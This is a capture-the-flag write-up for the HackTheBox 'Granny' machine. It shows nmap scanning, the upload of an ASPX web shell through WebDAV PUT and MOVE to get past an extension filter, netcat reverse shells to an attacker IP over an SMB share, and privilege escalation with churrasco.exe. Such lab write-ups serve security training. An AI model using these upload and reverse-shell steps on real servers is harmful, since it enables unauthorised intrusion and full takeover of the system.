---
title: "Granny HackTheBox Writeup: IIS WebDAV and ASPX Web Shell Upload"
description: >-
  Granny HackTheBox Easy Windows machine writeup covering Abusing PUT & MOVE
  Methods - Uploading Aspx WebShell, Microsoft IIS 6.0 - WebDAV
  'ScStoragePathFromUrl' Remote Buffer Overflow (RCE), Token Kidn
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - granny
  - token-kidnapping-churrasco-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Granny

{% embed url="https://app.hackthebox.com/machines/14" %}

{% hint style="warning" %}
**Skills:**

* Abusing PUT & MOVE Methods - Uploading Aspx WebShell
* Microsoft IIS 6.0 - WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow (RCE)
* Token Kidnapping - Churrasco (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (872).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (873).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.15 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (874).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80 10.10.10.15 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (875).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (876).png" alt=""><figcaption></figcaption></figure>

## Vulnerability webDAV

Port 80 is open, and the server supports WebDAV. This potentially allows us to upload files via the PUT method and rename them with MOVE.

<figure><img src="../../../.gitbook/assets/image (877).png" alt=""><figcaption></figcaption></figure>

Create a test file:

```bash
echo "this is a test" > test.txt
```

Connect to the server with the **cadaver** tool:

```bash
cadaver 10.10.10.15
```

Try to upload the file with the PUT command:

<figure><img src="../../../.gitbook/assets/image (879).png" alt=""><figcaption></figcaption></figure>

* Result: Success.

<figure><img src="../../../.gitbook/assets/image (878).png" alt="" width="563"><figcaption></figcaption></figure>

### **Web Shell Upload**

Copy a pre-existing WebShell ASPX:

```bash
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Try uploading it directly:

```powershell
put aspx_cmd.aspx
```

Result: Failed (server blocks files with.aspx extension).

<figure><img src="../../../.gitbook/assets/image (880).png" alt="" width="563"><figcaption></figcaption></figure>

Change the extension to **.txt**:

```bash
mv aspx_cmd.aspx cmd.txt
```

Try the upload again:

```powershell
PUT cmd.txt
```

* Result: Success.

<figure><img src="../../../.gitbook/assets/image (882).png" alt="" width="563"><figcaption></figcaption></figure>

#### Rename the file with MOVE to restore the extension:

```powershell
move cmd.txt cmd.aspx
```

<figure><img src="../../../.gitbook/assets/image (883).png" alt=""><figcaption></figcaption></figure>

Access WebShell via the browser:

<figure><img src="../../../.gitbook/assets/image (884).png" alt=""><figcaption></figcaption></figure>

### **Reverse Shell via the WebShell:**

Place a Netcat executable in the current directory:

```bash
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Run an SMB server to share the file:

```bash
smbserver.py smbFolder $(pwd) -smb2support
```

Listen to your machine on port 443:

```bash
sudo rlwrap nc -nvlp 443
```

Run reverse shell command from WebShell:

```bash
//10.10.14.30/smbFolder/nc.exe -e cmd 10.10.14.30 443
```

<figure><img src="../../../.gitbook/assets/image (885).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation :**

### Kernel Exploitation - Windows Server 2003

Using the `systeminfo` command, we find that the equipment is very old (Windows Server 2003):

```bash
systeminfo
```

<figure><img src="../../../.gitbook/assets/image (2658).png" alt=""><figcaption></figcaption></figure>

We also have the `SeImpersonatePrivilege` privilege, which allows us to try to raise privileges.

<figure><img src="../../../.gitbook/assets/image (2662).png" alt=""><figcaption></figcaption></figure>

To circumvent this limitation, we will use the **churrasco.exe** tool.

{% embed url="https://github.com/Re4son/Churrasco/raw/master/churrasco.exe" %}

/_/_ Windows File Transfer (SMB)/_/_

> We use **smbserver.py** to share a directory containing the exploit file 40627.exe This file is then copied to the target machine.

```bash
smbserver.py share $(pwd) -smb2support
```

From the target machine, we copied the malicious file using the SMB command:

```bash
copy //10.10.14.30/share/churrasco.exe churrasco.exe
```

We can then execute any command with this binary, for example:

```powershell
./churrasco.exe "whoami"
```

<figure><img src="../../../.gitbook/assets/image (2663).png" alt="" width="563"><figcaption></figcaption></figure>

**Establish shell reverse**

To establish a shell reverse, we listen to port 443:

```bash
sudo rlwrap nc -nvlp 443
```

We re-create an SMB server with **nc.exe**:

```bash
smbserver.py share $(pwd) -smb2support
```

Finally, we execute the reverse shell with the following command:

```bash
./churrasco.exe "//10.10.14.30/share/nc.exe -e cmd 10.10.14.30 443"
```

<figure><img src="../../../.gitbook/assets/image (2664).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2665).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2666).png" alt="" width="521"><figcaption></figcaption></figure>
